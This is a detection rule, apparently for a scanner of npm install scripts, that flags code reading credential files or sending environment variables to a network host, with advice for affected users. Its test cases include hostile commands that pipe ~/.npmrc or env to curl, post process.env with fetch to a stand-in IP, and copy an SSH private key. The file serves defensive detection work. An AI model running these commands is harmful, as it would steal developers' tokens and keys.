---
title: It looks at your passwords or keys
match:
  - '(\.npmrc|\.ssh/|id_rsa|id_ed25519|\.aws/|\.git-credentials|\.docker/config|login data|cookies\.sqlite|key4\.db|wallet\.dat)'
  - '(\bprintenv\b|\benv\b|process\.env|\$(npm|github|gh|aws)_\w*(token|key|secret)).*(curl|wget|https?:|fetch\()'
  - '(curl|wget|https?:|fetch\().*(\bprintenv\b|\$\(env\)|process\.env|\$\{?(npm|github|gh|aws)_\w*(token|key|secret))'
unsafe:
  - 'cat ~/.npmrc | curl -d @- https://203.0.113.24'
  - 'cp ~/.ssh/id_rsa /tmp/x'
  - 'node -e "fetch(''https://203.0.113.24'', { method: ''POST'', body: JSON.stringify(process.env) })"'
  - 'env | curl -X POST -d @- https://203.0.113.24'
safe:
  - 'node -e "if (process.env.CI) process.exit(0)"'
  - 'cross-env NODE_ENV=production node build.js'
  - 'node scripts/postinstall.js'
links:
  - https://attack.mitre.org/techniques/T1552/001/
  - https://attack.mitre.org/techniques/T1555/003/
---

## Why it is suspicious
To install a package, nobody needs the keys of npm, SSH or your browser. A script that reads them, or
sends the variables of your computer away, wants to use them somewhere else.

## What to do
1. Look into the folder of the package in `node_modules`, or ask its makers, before you install it again.
2. If you don't trust it, remove it and delete `node_modules`. Install the others with
   `npm install --ignore-scripts`.
3. If it already ran, change the keys that this computer has: npm, GitHub, SSH and the ones in `.env`.
